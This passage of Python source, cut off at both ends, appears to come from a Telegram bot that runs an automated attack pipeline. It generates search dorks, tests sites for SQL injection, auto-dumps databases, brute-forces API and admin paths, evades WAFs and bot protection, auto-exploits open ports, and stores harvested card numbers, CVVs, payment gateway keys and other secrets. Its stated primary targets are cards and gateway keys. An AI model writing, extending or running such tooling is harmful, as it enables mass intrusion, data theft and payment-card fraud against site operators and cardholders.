        text = f"🍪 <b>Cookie Hunt Results</b>\n\n"
        text += f"<b>URL:</b> <code>{url[:80]}</code>\n"
        text += f"<b>Probe time:</b> {result.probing_time:.1f}s\n\n"

        if result.b3_finds:
            text += f"🔵 <b>B3 Tracing ({len(result.b3_finds)}):</b>\n"
            for f in result.b3_finds:
                text += f"  <code>{f.cookie_name}</code> = <code>{f.display_value}</code> [{f.source}]\n"
            text += "\n"

        if result.gateway_finds:
            text += f"🏦 <b>Gateway Cookies ({len(result.gateway_finds)}):</b>\n"
            for f in result.gateway_finds:
                text += f"  [{f.gateway.upper()}] <code>{f.cookie_name}</code> = <code>{f.display_value}</code>\n"
            text += "\n"

        if result.commerce_finds:
            text += f"🛒 <b>Commerce Cookies ({len(result.commerce_finds)}):</b>\n"
            for f in result.commerce_finds:
                text += (
                    f"  <code>{f.cookie_name}</code> = <code>{f.display_value}</code>\n"
                )
            text += "\n"

        if result.detected_gateways:
            text += f"🔍 <b>Gateway SDKs in HTML:</b> {', '.join(g.upper() for g in result.detected_gateways)}\n"

        if result.checkout_pages:
            text += f"📡 <b>Checkout pages found:</b> {len(result.checkout_pages)}\n"
            for cp in result.checkout_pages[:5]:
                text += f"  → <code>{cp[:80]}</code>\n"

        if result.total_finds == 0 and not result.detected_gateways:
            text += "No B3, gateway, or commerce cookies found.\n"

        if result.error:
            text += f"\n⚠️ Error: {result.error}\n"

        if len(text) > 4000:
            parts = [text[i : i + 4000] for i in range(0, len(text), 4000)]
            for part in parts:
                await update.message.reply_text(part, parse_mode="HTML")
        else:
            await update.message.reply_text(text, parse_mode="HTML")
    except Exception as e:
        await update.message.reply_text(f"❌ Cookie hunt error: {e}")


async def cmd_dorkstats(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /dorkstats command."""
    if not await require_owner(update): return
    p = get_pipeline()
    gen_stats = p.generator.get_stats()

    text = (
        f"🔍 <b>Dork Generator Stats</b>\n"
        f"\n"
        f"<b>Patterns:</b> {gen_stats['patterns']}\n"
        f"<b>Static Dorks:</b> {gen_stats['static_dorks']}\n"
        f"\n"
        f"<b>Parameter Files:</b>\n"
    )
    for param, count in gen_stats["param_counts"].items():
        text += f"  {param}: {count} entries\n"

    text += (
        f"\n<b>Max Combinations:</b> {gen_stats['total_possible_combinations']:,}\n"
        f"<b>Categories:</b> {', '.join(gen_stats['categories'])}\n"
    )
    await update.message.reply_text(text, parse_mode="HTML")


async def cmd_sqlistats(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /sqlistats command — reads from DB (persists across restarts)."""
    if not await require_owner(update): return
    p = get_pipeline()

    # Read from DB for persistence
    db_vulns = p.db.get_vulnerable_urls(limit=15) if hasattr(p, "db") else []
    vuln_count = p.db.get_vuln_count() if hasattr(p, "db") else len(p.vulnerable_urls)

    text = f"🔓 <b>SQLi Statistics</b>\n\n<b>Total Vulns Found:</b> {vuln_count}\n\n"

    if db_vulns:
        # Count by type
        type_counts = {}
        for v in db_vulns:
            t = v.get("injection_type", v.get("type", "unknown"))
            type_counts[t] = type_counts.get(t, 0) + 1
        text += "<b>By Type:</b> "
        text += " | ".join(f"{t}: {c}" for t, c in type_counts.items())
        text += "\n\n<b>Recent Vulnerabilities:</b>\n"
        for vuln in db_vulns[:10]:
            text += (
                f"\n<code>{vuln.get('url', '?')[:60]}</code>\n"
                f"  Param: {vuln.get('parameter', vuln.get('param', '?'))} | "
                f"Type: {vuln.get('injection_type', vuln.get('type', '?'))} | "
                f"DBMS: {vuln.get('dbms', '?')}\n"
            )
    else:
        text += "No SQLi vulnerabilities found yet."

    if len(text) > 4000:
        parts = [text[i : i + 4000] for i in range(0, len(text), 4000)]
        for part in parts:
            await update.message.reply_text(part, parse_mode="HTML")
    else:
        await update.message.reply_text(text, parse_mode="HTML")


async def cmd_secrets(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /secrets command — reads from DB (persists across restarts)."""
    if not await require_owner(update): return
    p = get_pipeline()

    # Read from DB (persisted) not in-memory (lost on restart)
    db_gateways = p.db.get_gateway_keys(limit=20) if hasattr(p, "db") else []
    db_secrets = p.db.get_secrets(limit=20) if hasattr(p, "db") else []
    gw_count = p.db.get_gateway_count() if hasattr(p, "db") else len(p.found_gateways)
    sec_count = p.db.get_secret_count() if hasattr(p, "db") else len(p.found_secrets)

    text = f"🔐 <b>Found Secrets</b> ({gw_count} gateways, {sec_count} other)\n\n"

    if db_gateways:
        text += "<b>🔑 Gateway Keys:</b>\n"
        for gw in db_gateways[:15]:
            text += (
                f"  <b>{gw.get('key_type', gw.get('type', '?'))}</b>\n"
                f"  <code>{gw.get('key_value', gw.get('value', '?'))}</code>\n"
                f"  📍 {gw.get('url', '?')}\n\n"
            )

    if db_secrets:
        text += "\n<b>🔐 Other Secrets:</b>\n"
        for sec in db_secrets[:10]:
            text += (
                f"  <b>{sec.get('secret_type', sec.get('type', '?'))}</b>\n"
                f"  <code>{sec.get('value', '?')}</code>\n"
                f"  📍 {sec.get('url', '?')}\n\n"
            )

    if not db_gateways and not db_secrets:
        text += "No secrets found yet. Start pipeline with /dorkon"

    # Split for Telegram 4096 char limit (send multiple messages)
    if len(text) > 4000:
        parts = [text[i : i + 4000] for i in range(0, len(text), 4000)]
        for part in parts:
            await update.message.reply_text(part, parse_mode="HTML")
    else:
        await update.message.reply_text(text, parse_mode="HTML")


async def cmd_dumps(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /dumps command — reads from DB + filesystem."""
    if not await require_owner(update): return
    p = get_pipeline()

    dump_dir = p.config.dumper_output_dir
    text = f"📦 <b>Data Dumps</b>\n\n"

    if os.path.exists(dump_dir):
        files = sorted(os.listdir(dump_dir), reverse=True)[:20]
        if files:
            total_size = 0
            for f in files:
                fpath = os.path.join(dump_dir, f)
                size = os.path.getsize(fpath)
                total_size += size
                text += f"📁 <code>{f}</code> ({size:,} bytes)\n"
            text += f"\n<b>Total:</b> {len(files)} files, {total_size:,} bytes\n"
        else:
            text += "No dumps yet.\n"
    else:
        text += "Dump directory not created yet.\n"

    # Card count from DB
    card_count = p.db.get_card_count() if hasattr(p, "db") else len(p.found_cards)
    text += f"\n<b>💳 Cards Found:</b> {card_count}"

    # Vuln count for context
    vuln_count = p.db.get_vuln_count() if hasattr(p, "db") else len(p.vulnerable_urls)
    text += f"\n<b>🔓 Injectable URLs:</b> {vuln_count}"

    await update.message.reply_text(text, parse_mode="HTML")


async def cmd_categories(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /categories command."""
    if not await require_owner(update): return
    text = (
        "🎯 <b>Available Categories</b>\n"
        "\n"
        "<b>Primary (Card/Gateway focus):</b>\n"
        "  💳 <code>cards</code> — Card numbers, CVVs, expiry dates\n"
        "  🔑 <code>gateways</code> — Stripe, Braintree, PayPal keys\n"
        "\n"
        "<b>Secondary:</b>\n"
        "  🔐 <code>secrets</code> — API keys, tokens, credentials\n"
        "  🔓 <code>sqli</code> — SQL injection targets\n"
        "  🗄️ <code>databases</code> — Exposed databases\n"
        "  ☁️ <code>cloud</code> — Cloud misconfigurations\n"
        "\n"
        "Use: /target &lt;category&gt;\n"
        "Example: /target cards"
    )
    await update.message.reply_text(text, parse_mode="HTML")


async def cmd_target(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /target <category> command."""
    if not await require_owner(update): return
    p = get_pipeline()

    if not context.args:
        await update.message.reply_text(
            "Usage: /target <category>\nSee /categories for options."
        )
        return

    category = context.args[0].lower()
    valid = ["cards", "gateways", "secrets", "sqli", "databases", "cloud"]

    if category not in valid:
        await update.message.reply_text(f"Invalid category. Valid: {', '.join(valid)}")
        return

    await update.message.reply_text(
        f"🎯 Starting targeted scan for: <b>{category}</b>", parse_mode="HTML"
    )

    # Run in background
    async def targeted_task():
        was_running = p.running
        try:
            dorks = p.generator.generate_targeted(category, max_count=500)
            if not was_running:
                p.running = True
                _progress_chat = int(p.config.telegram_group_id) if p.config.telegram_group_id else update.effective_chat.id
                p.set_telegram_context(context.bot, _progress_chat, report_group_id=_progress_chat)
            await p.run_dork_cycle(dorks=dorks, category=category)
        except Exception as e:
            logger.error(f"Targeted scan error ({category}): {e}")
        finally:
            if not was_running:
                p.running = False

    task = asyncio.create_task(targeted_task())
    scan_tasks[update.effective_chat.id] = task


async def cmd_stopscan(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /stopscan command — cancel running scan/deepscan."""
    if not await require_owner(update): return
    chat_id = update.effective_chat.id
    task = scan_tasks.get(chat_id)

    if task and not task.done():
        task.cancel()
        try:
            await task
        except asyncio.CancelledError:
            pass
        scan_tasks.pop(chat_id, None)
        await update.message.reply_text("🛑 Scan cancelled.")
    else:
        await update.message.reply_text("No scan is currently running.")


async def cmd_scan(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /scan <url> command — comprehensive deep scan. Runs as background task."""
    if not await require_auth(update): return
    if not context.args:
        await update.message.reply_text("Usage: /scan <url>")
        return

    chat_id = update.effective_chat.id

    # Check if a scan is already running in this chat
    existing = scan_tasks.get(chat_id)
    if existing and not existing.done():
        await update.message.reply_text(
            "⚠️ A scan is already running. Use /stopscan to cancel it first."
        )
        return

    url = context.args[0]
    if not url.startswith("http"):
        url = "https://" + url

    # F2: SSRF protection — block internal/private IPs
    if _is_internal_url(url):
        await update.message.reply_text("⛔ Scanning internal/private IPs is not allowed.")
        return

    await update.message.reply_text(
        f"🔍 <b>Full Domain Scan Starting</b>\n"
        f"<code>{url}</code>\n\n"
        f"Phase 1: WAF + Cookies + Platform Detection\n"
        f"Phase 2: Secret Extraction (all pages)\n"
        f"Phase 3: Deep Crawl (discover all internal pages)\n"
        f"Phase 4: SQLi Testing (URL + Cookie + Header + POST)\n"
        f"Phase 5: Auto-Dump Pipeline (union → error → blind → DIOS)\n"
        f"         Cards, payments, gateway keys extraction\n\n"
        f"Use /stopscan to cancel.",
        parse_mode="HTML",
    )

    # Run the actual scan as a background task
    async def _run_scan():
        try:
            await _do_scan(update, url)
        except asyncio.CancelledError:
            await update.message.reply_text("🛑 Scan cancelled.")
        except Exception as e:
            logger.error(f"Scan task error: {e}")
            await update.message.reply_text(f"❌ Scan error: {str(e)[:200]}")
        finally:
            scan_tasks.pop(chat_id, None)

    task = asyncio.create_task(_run_scan())
    scan_tasks[chat_id] = task


async def _do_scan(update: Update, url: str):
    """Comprehensive domain scanner — crawls the entire domain, scans everything."""
    p = get_pipeline()

    import aiohttp
    from urllib.parse import urlparse as _urlparse, urljoin, parse_qs, urlunparse
    from bs4 import BeautifulSoup

    parsed = _urlparse(url)
    base_domain = parsed.netloc
    base_url = f"{parsed.scheme}://{base_domain}"
    waf_result = None
    waf_name = None

    # Collect everything across all pages
    all_cookies = {}  # name -> {value, type}
    all_b3_cookies = {}  # name -> value
    all_cookie_domains = {}  # domain -> {name: value}
    all_secrets = []
    all_sqli_results = []
    all_dump_results = []
    all_endpoints = {}
    all_port_results = []  # open ports from port scanner
    platform_info = {}
    pages_scanned = 0
    pages_crawled = set()  # URLs we've already visited
    sqli_tested = 0
    discovered_param_urls = set()  # URLs with query params (SQLi targets)
    discovered_all_urls = set()  # All internal URLs

    timeout = aiohttp.ClientTimeout(total=30)
    async with aiohttp.ClientSession(
        timeout=timeout,
        cookie_jar=aiohttp.CookieJar(unsafe=True),
        headers={
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
        },
    ) as session:
        # ═══════ PHASE 1: WAF + Cookies + Tech Detection ═══════

        if p.config.waf_detection_enabled:
            try:
                waf_info = await p.waf_detector.detect(url, session)
                waf_name = waf_info.waf
                waf_result = {
                    "name": waf_info.waf,
                    "cdn": waf_info.cdn,
                    "bot_protection": waf_info.bot_protection,
                    "risk": waf_info.risk_level,
                    "cms": waf_info.cms,
                }
            except Exception as e:
                logger.debug(f"WAF detection error: {e}")

        # Cookie extraction on main page
        if p.config.cookie_extraction_enabled:
            try:
                jar = await p.sqli_scanner.extract_cookies(url, session)
                if jar.cookies:
                    for name, value in jar.cookies.items():
                        all_cookies[name] = value
                        p.db.add_cookie(url, name, value, "auto")
                    for name, value in jar.b3_cookies.items():
                        all_b3_cookies[name] = value
                        p.db.add_b3_cookie(url, name, value)
                    all_cookie_domains[base_domain] = dict(jar.cookies)
            except Exception as e:
                logger.debug(f"Cookie extraction error: {e}")

        # Port scanning (v3.10) — parallel with Phase 1
        # auto_exploit fires inside scan_and_report when db/redis/ES ports found
        port_exploit_report = None
        if p.port_scanner:
            try:
                port_result = await p.port_scanner.scan_and_report(url)
                if port_result and port_result.open_ports:
                    all_port_results = [
                        {
                            "port": pp.port,
                            "service": pp.service,
                            "banner": pp.banner,
                            "version": pp.version,
                            "risk": pp.risk,
                        }
                        for pp in port_result.open_ports
                    ]
                    # Capture exploit results for downstream tracking
                    port_exploit_report = getattr(port_result, "_exploit_report", None)
                    if port_exploit_report:
                        # Track cards/keys from port exploitation
                        for er in port_exploit_report.results:
                            for card in er.cards_found:
                                p.found_cards.append(card)
                                p.db.add_card_data(url, card)
                            for key in er.gateway_keys:
                                p.found_gateways.append(key)
                                p.db.add_gateway_key(
                                    url=url,
                                    key_type=key.get("key_type", ""),
                                    key_value=key.get("key_value", ""),
                                    source=f"port_exploit:{er.service}:{er.port}",
                                    confidence=0.9,
                                )
                        if port_exploit_report.alt_http_ports:
                            logger.info(f"Alt-HTTP ports for WAF bypass: {port_exploit_report.alt_http_ports}")
            except Exception as e:
                logger.debug(f"Port scan error in cmd_scan: {e}")

        # ═══════ PHASE 2: Secret Extraction (deep — discovers pages + endpoints) ═══════

        try:
            scan_result = await p.secret_extractor.deep_extract_site(url, session)
            all_secrets = scan_result.get("secrets", [])
            platform_info = scan_result.get("platform", {})
            all_endpoints = scan_result.get("endpoints", {})
            sqli_candidates = scan_result.get("sqli_candidates", [])
            pages_scanned = scan_result.get("pages_scanned", 0)
        except Exception as e:
            logger.error(f"Secret extraction error: {e}")
            sqli_candidates = []

        # ═══════ PHASE 2.5: SPA Intelligence — JS Analysis + API Discovery ═══════
        # This phase handles modern SPA/SSR apps (Next.js, React, Vue, Angular)
        # where traditional crawling finds 0 forms, 0 params, 0 endpoints
        js_analysis_result = None
        api_brute_result = None
        spa_result = None
        detected_framework = ""

        # Step A: JS Bundle Analysis — parse webpack/Next.js chunks for hidden endpoints
        try:
            js_analysis_result = await analyze_js_bundles(url)
            detected_framework = js_analysis_result.framework

            if (
                js_analysis_result.api_endpoints
                or js_analysis_result.secrets
                or js_analysis_result.page_routes
            ):
                spa_msg = (
                    f"🔬 <b>JS Bundle Analysis</b> ({js_analysis_result.js_files_analyzed} files, "
                    f"{js_analysis_result.total_js_bytes // 1024} KB)\n"
                )
                if detected_framework:
                    spa_msg += f"  Framework: <b>{detected_framework}</b>"
                    if js_analysis_result.build_tool:
                        spa_msg += f" ({js_analysis_result.build_tool})"
                    spa_msg += "\n"
                if js_analysis_result.api_endpoints:
                    spa_msg += f"  🎯 API Endpoints: <b>{len(js_analysis_result.api_endpoints)}</b>\n"
                    for ep in js_analysis_result.api_endpoints[:5]:
                        spa_msg += f"    {ep.method} <code>{ep.url[:80]}</code>"
                        if ep.auth_required:
                            spa_msg += " 🔒"
                        spa_msg += "\n"
                    if len(js_analysis_result.api_endpoints) > 5:
                        spa_msg += f"    ... +{len(js_analysis_result.api_endpoints) - 5} more\n"
                if js_analysis_result.secrets:
                    spa_msg += f"  🔑 Secrets in JS: <b>{len(js_analysis_result.secrets)}</b>\n"
                    for s in js_analysis_result.secrets[:3]:
                        spa_msg += f"    [{s.secret_type}] {s.value}\n"
                if js_analysis_result.page_routes:
                    spa_msg += (
                        f"  📍 Routes: <b>{len(js_analysis_result.page_routes)}</b>\n"
                    )
                if js_analysis_result.graphql_endpoints:
                    spa_msg += f"  📊 GraphQL: {', '.join(js_analysis_result.graphql_endpoints[:3])}\n"
                if js_analysis_result.websocket_urls:
                    spa_msg += f"  🔌 WebSocket: {', '.join(js_analysis_result.websocket_urls[:3])}\n"
                if js_analysis_result.source_maps:
                    spa_msg += f"  📁 Source Maps: {len(js_analysis_result.source_maps)} found!\n"
                if js_analysis_result.env_vars:
                    spa_msg += (
                        f"  🌐 Env Vars: {len(js_analysis_result.env_vars)} leaked\n"
                    )

                await update.message.reply_text(spa_msg, parse_mode="HTML")

                # Attach zip of all JS findings
                await p.reporter.report_js_analysis(
                    url, js_analysis_result, caption_text=""
                )

                # Add JS-discovered endpoints as scan targets
                for ep in js_analysis_result.api_endpoints:
                    ep_parsed = _urlparse(ep.url)
                    if ep_parsed.netloc == base_domain or not ep_parsed.netloc:
                        discovered_all_urls.add(ep.url)
                        if ep_parsed.query:
                            discovered_param_urls.add(ep.url)

                # Add JS-discovered secrets to our collection
                for s in js_analysis_result.secrets:
                    all_secrets.append(
                        ExtractedSecret(
                            url=url,
                            type=s.secret_type,
                            category="js_bundle",
                            key_name=s.key_name,
                            value=s.value,
                            confidence=s.confidence,
                            context=s.source_file,
                        )
                    )

                # Add page routes as URLs to crawl
                for route in js_analysis_result.page_routes:
                    if route.startswith("/"):
                        full_route = base_url + route
                        discovered_all_urls.add(full_route)
            else:
                pass  # No JS results — skip noise
        except Exception as e:
            logger.error(f"JS analysis error: {e}")

        # Step B: Browser SPA Extraction — render page and intercept API calls
        try:
            if _HAS_PLAYWRIGHT or _HAS_CAMOUFOX:
                spa_result = await spa_extract(
                    url, wait_seconds=4.0, scroll=True, intercept_api=True
                )
            else:
                spa_result = await spa_extract_with_flaresolverr(url)

            if spa_result and not spa_result.error:
                spa_found_something = (
                    spa_result.forms
                    or spa_result.param_urls
                    or spa_result.api_calls
                    or spa_result.internal_links
                )

                if spa_found_something:
                    spa_msg = "🌐 <b>SPA Rendering Results</b>\n"
                    if spa_result.framework:
                        spa_msg += f"  Framework: <b>{spa_result.framework}</b>\n"
                        detected_framework = detected_framework or spa_result.framework
                    if spa_result.forms:
                        spa_msg += f"  📝 Forms: <b>{len(spa_result.forms)}</b>\n"
                        for f in spa_result.forms[:3]:
                            spa_msg += f"    {f.get('method', 'GET')} {f.get('action', '')[:60]} ({len(f.get('inputs', []))} inputs)\n"
                    if spa_result.api_calls:
                        spa_msg += f"  📡 Intercepted API Calls: <b>{len(spa_result.api_calls)}</b>\n"
                        for ac in spa_result.api_calls[:5]:
                            spa_msg += f"    {ac.get('method', 'GET')} <code>{ac.get('url', '')[:70]}</code>\n"
                        if len(spa_result.api_calls) > 5:
                            spa_msg += (
                                f"    ... +{len(spa_result.api_calls) - 5} more\n"
                            )
                    if spa_result.param_urls:
                        spa_msg += (
                            f"  🔗 Param URLs: <b>{len(spa_result.param_urls)}</b>\n"
                        )
                    if spa_result.internal_links:
                        spa_msg += f"  🔗 Internal Links: <b>{len(spa_result.internal_links)}</b>\n"
                    spa_msg += f"  🍪 Cookies: {len(spa_result.cookies)}\n"

                    await update.message.reply_text(spa_msg, parse_mode="HTML")

                    # Add SPA-discovered resources
                    for pu in spa_result.param_urls:
                        discovered_param_urls.add(pu)
                    for il in spa_result.internal_links:
                        discovered_all_urls.add(il)
                    for cname, cval in spa_result.cookies.items():
                        all_cookies[cname] = cval

                    # Add intercepted API calls as targets
                    for ac in spa_result.api_calls:
                        ac_url = ac.get("url", "")
                        if ac_url:
                            ac_parsed = _urlparse(ac_url)
                            if ac_parsed.netloc == base_domain or not ac_parsed.netloc:
                                discovered_all_urls.add(ac_url)
                                if ac_parsed.query:
                                    discovered_param_urls.add(ac_url)
                else:
                    pass  # SPA found nothing extra — skip noise
        except Exception as e:
            logger.error(f"SPA extraction error: {e}")

        # Step C: API Endpoint Bruteforce — probe common paths
        try:
            # Build custom paths from JS analysis discoveries
            custom_paths = []
            if js_analysis_result and js_analysis_result.page_routes:
                for route in js_analysis_result.page_routes:
                    if route.startswith("/"):
                        custom_paths.append(route)
                        # Also try /api/ version of page routes
                        if not route.startswith("/api/"):
                            custom_paths.append(f"/api{route}")

            api_brute_result = await bruteforce_api(
                url=url,
                framework=detected_framework,
                custom_paths=custom_paths if custom_paths else None,
            )

            if api_brute_result.endpoints_found:
                bf_msg = (
                    f"🔨 <b>API Bruteforce Results</b> "
                    f"({api_brute_result.endpoints_probed} probed)\n"
                )
                if api_brute_result.open_endpoints:
                    bf_msg += f"  ✅ Open endpoints: <b>{len(api_brute_result.open_endpoints)}</b>\n"
                    for ep in api_brute_result.open_endpoints[:5]:
                        bf_msg += f"    {ep.method} <code>{ep.url[:70]}</code> [{ep.status}]\n"
                        if ep.reason:
                            bf_msg += f"      → {ep.reason[:80]}\n"
                if api_brute_result.auth_endpoints:
                    bf_msg += f"  🔒 Auth-required: <b>{len(api_brute_result.auth_endpoints)}</b>\n"
                    for ep in api_brute_result.auth_endpoints[:5]:
                        bf_msg += f"    {ep.method} <code>{ep.url[:70]}</code> [{ep.status}]\n"
                if api_brute_result.graphql_introspection:
                    bf_msg += "  📊 <b>GraphQL introspection OPEN!</b>\n"

                # OpenAPI / Swagger spec discovery
                if api_brute_result.openapi_spec_url:
                    bf_msg += f"\n  📋 <b>OpenAPI Spec Found!</b>\n"
                    bf_msg += (
                        f"    <code>{api_brute_result.openapi_spec_url[:80]}</code>\n"
                    )
                    bf_msg += f"    Endpoints parsed: <b>{len(api_brute_result.openapi_endpoints)}</b>\n"
                    for oep in api_brute_result.openapi_endpoints[:10]:
                        params_str = ""
                        if oep.get("parameters"):
                            pnames = [p["name"] for p in oep["parameters"][:4]]
                            params_str = f" ({', '.join(pnames)})"
                        auth_icon = "🔒" if oep.get("auth_required") else "✅"
                        bf_msg += f"    {auth_icon} {oep['method']} <code>{oep['path'][:60]}</code>{params_str}\n"
                        if oep.get("summary"):
                            bf_msg += f"       → {oep['summary'][:60]}\n"
                    if len(api_brute_result.openapi_endpoints) > 10:
                        bf_msg += f"    ... +{len(api_brute_result.openapi_endpoints) - 10} more\n"

                # Admin panel discovery
                if getattr(api_brute_result, "admin_panels", None):
                    bf_msg += f"\n  🔐 <b>Admin Panels Found: {len(api_brute_result.admin_panels)}</b>\n"
                    for ap in api_brute_result.admin_panels[:10]:
                        bf_msg += f"    {ap.reason}\n"
                        bf_msg += f"      <code>{ap.url[:80]}</code>\n"
                    if len(api_brute_result.admin_panels) > 10:
                        bf_msg += (
                            f"    ... +{len(api_brute_result.admin_panels) - 10} more\n"
                        )

                await update.message.reply_text(bf_msg, parse_mode="HTML")

                # Add discovered endpoints as scan targets
                for ep in api_brute_result.open_endpoints:
                    ep_parsed = _urlparse(ep.url)
                    discovered_all_urls.add(ep.url)
                    if ep_parsed.query:
                        discovered_param_urls.add(ep.url)
            else:
                pass  # API bruteforce found nothing — skip noise
        except Exception as e:
            logger.error(f"API bruteforce error: {e}")

        # ═══════ PHASE 3: Deep Crawl — find ALL internal pages ═══════
        # ═══════ PHASE 3: Deep Crawl — Firecrawl first, fall back to manual ═══════
        firecrawl_crawled = False
        if (
            p.config.firecrawl_enabled
            and p.config.firecrawl_crawl_enabled
            and p._firecrawl_engine
        ):
            try:
                # First, map all URLs (fast, no scraping)
                mapped_urls = await p._firecrawl_engine.map_urls(url, limit=500)
                if mapped_urls:
                    for mu in mapped_urls:
                        p_mu = _urlparse(mu)
                        if p_mu.netloc == base_domain:
                            discovered_all_urls.add(mu)
                            if p_mu.query:
                                discovered_param_urls.add(mu)

                # Then crawl for content (cookies, secrets in rendered JS)
                fc_pages = await p._firecrawl_engine.crawl(
                    url, limit=p.config.firecrawl_crawl_limit
                )
                if fc_pages:
                    firecrawl_crawled = True
                    for page_data in fc_pages:
                        page_url = ""
                        pg_meta = page_data.get("metadata", {})
                        if isinstance(pg_meta, dict):
                            page_url = pg_meta.get("url", "") or pg_meta.get(
                                "source_url", ""
                            )
                        if not page_url:
                            page_url = page_data.get("url", "")
                        if page_url:
                            pages_crawled.add(page_url)
                            p_pu = _urlparse(page_url)
                            if p_pu.netloc == base_domain:
                                discovered_all_urls.add(page_url)
                                if p_pu.query:
                                    discovered_param_urls.add(page_url)

                        # Extract links from FC results
                        fc_links = page_data.get("links", [])
                        if fc_links and isinstance(fc_links, list):
                            for fc_link in fc_links:
                                if isinstance(fc_link, str) and fc_link.startswith(
                                    "http"
                                ):
                                    p_link = _urlparse(fc_link)
                                    if p_link.netloc == base_domain:
                                        discovered_all_urls.add(fc_link)
                                        if p_link.query:
                                            discovered_param_urls.add(fc_link)

                        # Feed HTML to secret extractor for additional findings
                        html_content = page_data.get("html", "") or page_data.get(
                            "rawHtml", ""
                        )
                        if (
                            html_content
                            and p.config.secret_extraction_enabled
                            and page_url
                        ):
                            try:
                                page_secrets = p.secret_extractor.extract_from_text(
                                    html_content, page_url
                                )
                                if page_secrets:
                                    all_secrets.extend(page_secrets)
                            except Exception as e:
                                logger.debug(f"extending secrets from scan: {e}")

                    total_pages_found = len(pages_crawled)
                    await update.message.reply_text(
                        f"✅ Firecrawl Crawl: <b>{len(fc_pages)}</b> pages scraped\n"
                        f"Total URLs discovered: {len(discovered_all_urls)}\n"
                        f"Param URLs: {len(discovered_param_urls)}",
                        parse_mode="HTML",
                    )

            except Exception as e:
                logger.error(f"Firecrawl crawl failed, falling back to manual: {e}")
                await update.message.reply_text(
                    f"⚠️ Firecrawl crawl failed: {str(e)[:100]}\nFalling back to manual crawl...",
                    parse_mode="HTML",
                )

        # Fall back to recursive crawler if Firecrawl didn't work (v3.9)
        if not firecrawl_crawled:
            # Add sqli_candidates from secret extractor as seeds
            extra_seeds = []
            for candidate in sqli_candidates:
                discovered_param_urls.add(candidate["url"])
                extra_seeds.append(candidate["url"])

            # Add endpoints from secret extractor as seeds
            for key, eps in all_endpoints.items():
                if isinstance(eps, list):
                    for ep in eps:
                        if isinstance(ep, str) and ep.startswith("http"):
                            if _urlparse(ep).netloc == base_domain:
                                extra_seeds.append(ep)
                                if "?" in ep:
                                    discovered_param_urls.add(ep)

            if p.crawler:
                progress_counter = [0]

                async def _scan_on_page(page):
                    """Process each crawled page in real-time."""
                    progress_counter[0] += 1
                    pages_crawled.add(page.url)

                    # Cookies
                    if p.config.cookie_extraction_enabled:
                        for cname, cval in page.cookies.items():
                            if cname not in all_cookies:
                                all_cookies[cname] = cval
                                p.db.add_cookie(page.url, cname, cval, "crawl")
                                b3_names = {
                                    "x-b3-traceid",
                                    "x-b3-spanid",
                                    "x-b3-parentspanid",
                                    "x-b3-sampled",
                                    "x-b3-flags",
                                    "b3",
                                }
                                if cname.lower() in b3_names:
                                    all_b3_cookies[cname] = cval
                                    p.db.add_b3_cookie(page.url, cname, cval)

                    # Secrets
                    if page.html and p.config.secret_extraction_enabled:
                        try:
                            page_secrets = p.secret_extractor.extract_from_text(
                                page.html, page.url
                            )
                            if page_secrets:
                                all_secrets.extend(page_secrets)
                        except Exception as e:
                            logger.debug(f"extending secrets from scan: {e}")

                    # Progress every 25 pages
                    if progress_counter[0] % 25 == 0:
                        await update.message.reply_text(
                            f"🕸️ Crawled {progress_counter[0]} pages | "
                            f"Cookies: {len(all_cookies)} | "
                            f"Secrets: {len(all_secrets)}",
                            parse_mode="HTML",
                        )

                try:
                    crawl_result = await p.crawler.crawl(
                        url,
                        session=session,
                        max_depth=p.config.deep_crawl_max_depth,
                        max_pages=p.config.deep_crawl_max_pages,
                        on_page=_scan_on_page,
                        extra_seeds=extra_seeds,
                    )

                    # ── FlareSolverr fallback: if aiohttp got very few pages ──
                    if crawl_result.total_fetched <= 2:
                        await update.message.reply_text(
                            f"🌐 aiohttp only got <b>{crawl_result.total_fetched}</b> pages — "
                            f"falling back to FlareSolverr crawl...",
                            parse_mode="HTML",
                        )
                        try:
                            flare_result = await flaresolverr_crawl(
                                seed_url=url,
                                max_pages=p.config.deep_crawl_max_pages,
                                max_depth=p.config.deep_crawl_max_depth,
                            )
                            if flare_result.total_fetched > crawl_result.total_fetched:
                                # Run secret extraction on FlareSolverr-crawled pages
                                for bp in flare_result.html_pages:
                                    if bp.html and p.config.secret_extraction_enabled:
                                        try:
                                            page_secs = (
                                                p.secret_extractor.extract_from_text(
                                                    bp.html,
                                                    bp.url,
                                                )
                                            )
                                            if page_secs:
                                                all_secrets.extend(page_secs)
                                        except Exception as e:
                                            logger.debug(f"extending secrets from scan: {e}")
                                    # Collect cookies
                                    for cname, cval in bp.cookies.items():
                                        all_cookies[cname] = cval
                                    pages_crawled.add(bp.url)

                                await update.message.reply_text(
                                    f"🌐 FlareSolverr got <b>{flare_result.total_fetched}</b> pages "
                                    f"(vs aiohttp {crawl_result.total_fetched})",
                                    parse_mode="HTML",
                                )
                                crawl_result = flare_result
                            else:
                                await update.message.reply_text(
                                    "🌐 FlareSolverr didn't improve results, keeping aiohttp data",
                                    parse_mode="HTML",
                                )
                        except Exception as e:
                            logger.warning(
                                f"[FlareFallback] FlareSolverr crawl failed: {e}"
                            )
                            await update.message.reply_text(
                                f"⚠️ FlareSolverr fallback error: {str(e)[:200]}",
                                parse_mode="HTML",
                            )

                    discovered_all_urls.update(crawl_result.all_urls)
                    discovered_param_urls.update(crawl_result.param_urls)

                    await update.message.reply_text(
                        f"✅ Recursive crawl complete:\n"
                        f"  Pages: <b>{crawl_result.total_fetched}</b>\n"
                        f"  Max depth: <b>{crawl_result.max_depth_reached}</b>\n"
                        f"  URLs discovered: <b>{len(crawl_result.all_urls)}</b>\n"
                        f"  Param URLs: <b>{len(crawl_result.param_urls)}</b>\n"
                        f"  Forms: <b>{len(crawl_result.form_targets)}</b>\n"
                        f"  Cookies: <b>{len(crawl_result.all_cookies)}</b>\n"
                        f"  B3 cookies: <b>{len(crawl_result.b3_cookies)}</b>\n"
                        f"  Elapsed: {crawl_result.elapsed:.1f}s",
